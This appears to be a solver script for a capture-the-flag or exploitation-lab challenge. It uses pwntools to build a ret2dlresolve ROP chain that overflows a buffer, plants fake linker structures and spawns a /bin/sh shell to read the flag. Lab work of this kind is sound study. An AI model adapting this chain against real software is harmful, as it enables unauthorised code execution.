"""20 ret2dlresolve: no leak possible, so ask the dynamic linker to resolve system() for us. Stage 1 reads fake
relocation/symbol/string structures into .bss; stage 2 jumps to the PLT resolver with a fake reloc index."""
from common import chall, start, step, show, done, find_flag, protections, buffer_offset
from pwn import ROP, Ret2dlresolvePayload

elf, path, _ = chall("20")
show("protections", protections(elf))
off = buffer_offset(path)
dl = Ret2dlresolvePayload(elf, symbol="system", args=["/bin/sh"])
show("fake structures at", hex(dl.data_addr))
rop = ROP(elf)
rop.raw(rop.find_gadget(["ret"])[0])           # stack alignment for system()
rop.read(0, dl.data_addr, len(dl.payload))      # stage 1: our fake structures into .bss
rop.ret2dlresolve(dl)                           # stage 2: _dl_runtime_resolve(link_map, fake index)
print(rop.dump())
step("Send the overflow (padded to the full read size), then the fake structures")
_, io = start("20")
io.send((b"A" * off + rop.chain()).ljust(0x200, b"\x00"))
io.send(dl.payload)
io.sendline(b"cat flag.txt; exit")
out = io.recvall(timeout=3)
show("shell output", out)
done(find_flag(out))
